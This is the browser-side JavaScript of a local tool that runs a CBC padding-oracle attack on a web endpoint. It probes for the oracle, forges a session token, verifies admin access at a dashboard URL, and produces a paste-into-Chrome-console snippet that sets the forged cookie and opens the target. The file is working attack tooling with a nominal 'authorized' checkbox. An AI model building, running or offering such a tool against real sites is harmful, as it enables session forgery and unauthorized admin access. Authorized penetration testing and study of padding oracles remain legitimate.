(() => {
  "use strict";

  const $ = (id) => document.getElementById(id);
  let busy = false;
  let pollTimer = null;
  let verifyTouched = false;

  async function api(path, options = {}) {
    const response = await fetch(path, options);
    let data = {};
    try {
      data = await response.json();
    } catch {
      /* empty body */
    }
    if (!response.ok) {
      throw new Error(data.error || `HTTP ${response.status}`);
    }
    return data;
  }

  function esc(value) {
    return String(value ?? "").replace(/[&<>"']/g, (character) => {
      const map = {
        "&": "&amp;",
        "<": "&lt;",
        ">": "&gt;",
        '"': "&quot;",
        "'": "&#39;",
      };
      return map[character];
    });
  }

  function el(tag, className, text) {
    const node = document.createElement(tag);
    if (className) node.className = className;
    if (text !== undefined) node.textContent = text;
    return node;
  }

  function setStatus(text, className) {
    const pill = $("status-pill");
    pill.textContent = text;
    pill.className = `pill ${className}`;
  }

  function addLog(line) {
    const log = $("log");
    const prefix = log.textContent.trim() ? "\n" : "";
    log.textContent += prefix + line;
    log.scrollTop = log.scrollHeight;
  }

  function updateButtons() {
    const allowed = $("authorized").checked && !busy;
    $("probe-btn").disabled = !allowed;
    $("forge-btn").disabled = !allowed;
    $("reset-btn").disabled = busy;
  }

  async function loadConfig(reset = false) {
    try {
      const config = await api("/api/config");
      if (config.error) {
        $("target-summary").textContent = "config error";
        addLog(`Config error: ${config.error}`);
        return;
      }

      $("oracle-url").value = config.oracle_url || "";
      $("method").value = config.method || "POST";
      $("token-location").value = config.token_location || "json";
      $("token-name").value = config.token_name || "";
      $("token-encoding").value = config.token_encoding || "base64";
      $("accepted-status").value = (config.accepted_status || []).join(", ");
      $("timeout").value = config.timeout ?? 10;
      $("retries").value = config.retries ?? 2;
      $("body-template").value = config.body_template || "";
      $("config-note").textContent = `Report: ${config.report_path}`;

      toggleBodyTemplate();
      targetSummary();

      if (reset) {
        verifyTouched = false;
        syncVerifyDefault(true);
      } else if (!$("verify-url").value.trim()) {
        syncVerifyDefault(true);
      }
    } catch (error) {
      addLog(`Could not load configuration: ${error.message}`);
    }
  }

  function targetSummary() {
    try {
      const url = new URL($("oracle-url").value.trim());
      $("target-summary").textContent = url.origin;
    } catch {
      $("target-summary").textContent = "not set";
    }
  }

  function syncVerifyDefault(force = false) {
    if (!force && verifyTouched) return;
    try {
      const url = new URL($("oracle-url").value.trim());
      const base = url.pathname.replace(/\/[^/]*$/, "");
      $("verify-url").value = `${url.origin}${base}/dashboard`;
    } catch {
      /* the user is still typing */
    }
  }

  function toggleBodyTemplate() {
    const isBody = $("token-location").value === "body";
    $("body-template-field").classList.toggle("hidden", !isBody);
  }

  function collectOracle() {
    const url = $("oracle-url").value.trim();
    if (!url) throw new Error("Oracle endpoint URL is required");
    if (!/^https?:\/\//i.test(url)) {
      throw new Error("Oracle endpoint must start with http:// or https://");
    }

    const codes = $("accepted-status")
      .value.split(/[,\s]+/)
      .filter(Boolean)
      .map(Number);
    if (!codes.length) {
      throw new Error("Enter accepted status codes, for example: 200, 403");
    }
    if (codes.some((code) => !Number.isInteger(code) || code < 100 || code > 599)) {
      throw new Error("Status codes must be numbers between 100 and 599");
    }

    const timeout = Number($("timeout").value);
    if (!Number.isFinite(timeout) || timeout <= 0) {
      throw new Error("Timeout must be a positive number of seconds");
    }
    const retriesText = $("retries").value.trim();
    const retries = retriesText === "" ? 2 : Number(retriesText);
    if (!Number.isInteger(retries) || retries < 0 || retries > 10) {
      throw new Error("Retries must be a whole number from 0 to 10");
    }

    const location = $("token-location").value;
    const oracle = {
      url,
      method: $("method").value,
      token_location: location,
      token_name: $("token-name").value.trim(),
      token_encoding: $("token-encoding").value,
      accepted_status: codes,
      timeout,
      retries,
    };

    if (location === "body") {
      const template = $("body-template").value;
      if (!template.includes("{token}")) {
        throw new Error("Body template must contain the {token} placeholder");
      }
      oracle.body_template = template;
    }
    return oracle;
  }

  function showProgress(show) {
    $("progress-card").classList.toggle("hidden", !show);
  }

  function hideResult() {
    $("result-card").classList.add("hidden");
  }

  async function startJob(kind) {
    if (busy || !$("authorized").checked) return;

    let oracle;
    try {
      oracle = collectOracle();
    } catch (error) {
      setStatus("Check target", "error");
      addLog(`Target settings: ${error.message}`);
      return;
    }

    const body =
      kind === "probe"
        ? { authorized: true, oracle, token: $("token").value.trim() }
        : {
            authorized: true,
            oracle,
            payload: $("payload").value,
            workers: Number($("workers").value) || 8,
            cookie_name: $("cookie-name").value.trim(),
            verify_url: $("verify-url").value.trim(),
            verify_marker: $("verify-marker").value.trim(),
            verify_status: Number($("verify-status").value) || 200,
          };

    busy = true;
    updateButtons();
    hideResult();
    showProgress(true);
    $("bar-fill").style.width = "0%";
    $("progress-text").textContent = "0%";
    $("phase").textContent = "Starting…";
    $("progress-message").textContent = "";
    setStatus("Running", "running");

    try {
      await api(`/api/${kind}`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify(body),
      });
      startPolling();
    } catch (error) {
      busy = false;
      updateButtons();
      setStatus("Error", "error");
      showProgress(false);
      addLog(`Could not start job: ${error.message}`);
    }
  }

  function startPolling() {
    stopPolling();
    pollTimer = setInterval(poll, 800);
    poll();
  }

  function stopPolling() {
    if (pollTimer !== null) {
      clearInterval(pollTimer);
      pollTimer = null;
    }
  }

  async function poll() {
    let job;
    try {
      job = await api("/api/status");
    } catch (error) {
      stopPolling();
      busy = false;
      updateButtons();
      setStatus("Error", "error");
      addLog(`Lost contact with the local server: ${error.message}`);
      return;
    }

    if (!job || job.state === "idle") return;

    render(job);

    if (job.state !== "running") {
      stopPolling();
      busy = false;
      updateButtons();
    }
  }

  function render(job) {
    const total = Number(job.total) || 0;
    const done = Number(job.done) || 0;
    const percent = total > 0 ? Math.min(100, Math.round((done / total) * 100)) : 0;

    $("bar-fill").style.width = `${percent}%`;
    $("progress-text").textContent = `${percent}% · ${job.probes || 0} probes`;
    $("phase").textContent = phaseLabel(job.phase);
    $("progress-message").textContent = job.message || "";

    if (Array.isArray(job.logs) && job.logs.length) {
      $("log").textContent = job.logs.join("\n");
      $("log").scrollTop = $("log").scrollHeight;
    }

    if (job.state === "running") {
      setStatus("Running", "running");
    } else if (job.state === "error") {
      setStatus("Error", "error");
      showResultError(job.error || "Unknown error");
    } else if (job.result) {
      renderResult(job);
    }
  }

  function phaseLabel(phase) {
    const labels = {
      starting: "Starting…",
      searching: "Searching for a valid token",
      detecting: "Detecting the padding oracle",
      forging: "Forging the token",
      checking: "Submitting the forged token",
      verifying: "Verifying admin access",
    };
    return labels[phase] || "Working…";
  }

  function setOutcome(label, className) {
    const pill = $("outcome");
    pill.textContent = label;
    pill.className = `pill ${className}`;
  }

  function outcomeClass(outcome) {
    if (outcome === "SUCCESS") return "success";
    if (outcome === "FAILED") return "failed";
    return "unverified";
  }

  function evidenceList(items) {
    const list = el("ul", "evidence");
    for (const item of items || []) {
      list.append(el("li", null, String(item)));
    }
    return list;
  }

  function tokenRow(token, hint) {
    const wrapper = el("div");
    wrapper.append(el("p", "muted small", hint));
    const row = el("div", "token-row");
    const code = el("code", null, token);
    const button = el("button", "btn tiny secondary", "Copy");
    button.type = "button";
    button.addEventListener("click", async () => {
      try {
        await navigator.clipboard.writeText(token);
        button.textContent = "Copied";
      } catch {
        button.textContent = "Select manually";
      }
      setTimeout(() => {
        button.textContent = "Copy";
      }, 1400);
    });
    row.append(code, button);
    wrapper.append(row);
    return wrapper;
  }

  function snippetRow(snippet, hint) {
    const wrapper = el("div");
    wrapper.append(el("p", "muted small", hint));
    const row = el("div", "token-row");
    const code = el("code", "console-snippet", snippet);
    const button = el("button", "btn tiny secondary", "Copy");
    button.type = "button";
    button.addEventListener("click", async () => {
      try {
        await navigator.clipboard.writeText(snippet);
        button.textContent = "Copied";
      } catch {
        button.textContent = "Select manually";
      }
      setTimeout(() => {
        button.textContent = "Copy";
      }, 1400);
    });
    row.append(code, button);
    wrapper.append(row);
    return wrapper;
  }

  function chromeConsoleSnippet(result) {
    const cookieName = result.cookie_name || "vault_session";
    const verifyUrl = result.verify_url || "/dashboard";
    const secure = String(verifyUrl).startsWith("https://") ? "; Secure" : "";
    return (
      `document.cookie = "${cookieName}=${result.forged_token}; path=/${secure}; SameSite=Lax";\n` +
      `location.href = "${verifyUrl}";`
    );
  }

  function renderResult(job) {
    const result = job.result;
    const card = $("result-card");
    const body = $("result-body");
    body.innerHTML = "";
    card.classList.remove("hidden");

    if (job.kind === "probe") {
      const verdict = result.verdict || "INCONCLUSIVE";
      const className =
        verdict === "PADDING_ORACLE"
          ? "success"
          : verdict === "NO_ORACLE"
            ? "failed"
            : "unverified";
      setOutcome(verdict, className);
      body.append(
        el(
          "p",
          null,
          verdict === "PADDING_ORACLE"
            ? "The endpoint reliably distinguishes valid from invalid padding. The attack can proceed."
            : "The endpoint did not show a reliable padding difference. Do not continue.",
        ),
      );
      body.append(el("p", "muted small", `Probes: ${result.probes || 0} · Website: ${result.website || ""}`));
      body.append(evidenceList(result.evidence));
      if (result.sample_token) {
        body.append(
          tokenRow(result.sample_token, "Valid-padding sample token used for detection:"),
        );
      }
      return;
    }

    const outcome = result.outcome || "UNVERIFIED";
    setOutcome(outcome, outcomeClass(outcome));
    body.append(el("p", "muted small", `Website: ${result.website || ""} · Payload: ${result.payload || ""}`));

    const statusRow = el("p", "muted small");
    statusRow.textContent = `Oracle endpoint: HTTP ${result.oracle_status} · Verify: ${
      result.verify_status === null || result.verify_status === undefined
        ? "not checked"
        : `HTTP ${result.verify_status}`
    } · Probes: ${result.probes || 0}`;
    body.append(statusRow);

    body.append(
      tokenRow(
        result.forged_token,
        `Forged token — send it as Cookie: ${result.cookie_name}=<token>`,
      ),
    );
    body.append(
      snippetRow(
        chromeConsoleSnippet(result),
        "Test it in Chrome: open the target site, press F12 → Console, paste this, then press Enter:",
      ),
    );
    body.append(evidenceList(result.evidence));

    const footer = el("p", "muted small");
    footer.append(
      el("code", null, result.report_path || "cbc-attack-report.json"),
      document.createTextNode(" · "),
    );
    const link = el("a", null, "Download report");
    link.href = "/api/report?download=1";
    footer.append(link);
    body.append(footer);
  }

  function showResultError(message) {
    const card = $("result-card");
    const body = $("result-body");
    body.innerHTML = "";
    card.classList.remove("hidden");
    setOutcome("ERROR", "error");
    body.append(el("p", null, message));
  }

  $("authorized").addEventListener("change", updateButtons);
  $("probe-btn").addEventListener("click", () => startJob("probe"));
  $("forge-btn").addEventListener("click", () => startJob("forge"));
  $("token-location").addEventListener("change", toggleBodyTemplate);
  $("oracle-url").addEventListener("input", () => {
    targetSummary();
    syncVerifyDefault();
  });
  $("verify-url").addEventListener("input", () => {
    verifyTouched = true;
  });
  $("reload-config").addEventListener("click", () => loadConfig(true));

  $("reset-btn").addEventListener("click", () => {
    hideResult();
    showProgress(false);
    setStatus("Idle", "idle");
    $("log").textContent = "Ready.";
    $("bar-fill").style.width = "0%";
    $("progress-text").textContent = "0%";
  });

  $("clear-log").addEventListener("click", () => {
    $("log").textContent = "";
  });

  document.addEventListener("keydown", (event) => {
    if ((event.metaKey || event.ctrlKey) && event.key === "Enter") {
      event.preventDefault();
      startJob("forge");
    }
  });

  loadConfig();
  updateButtons();
})();
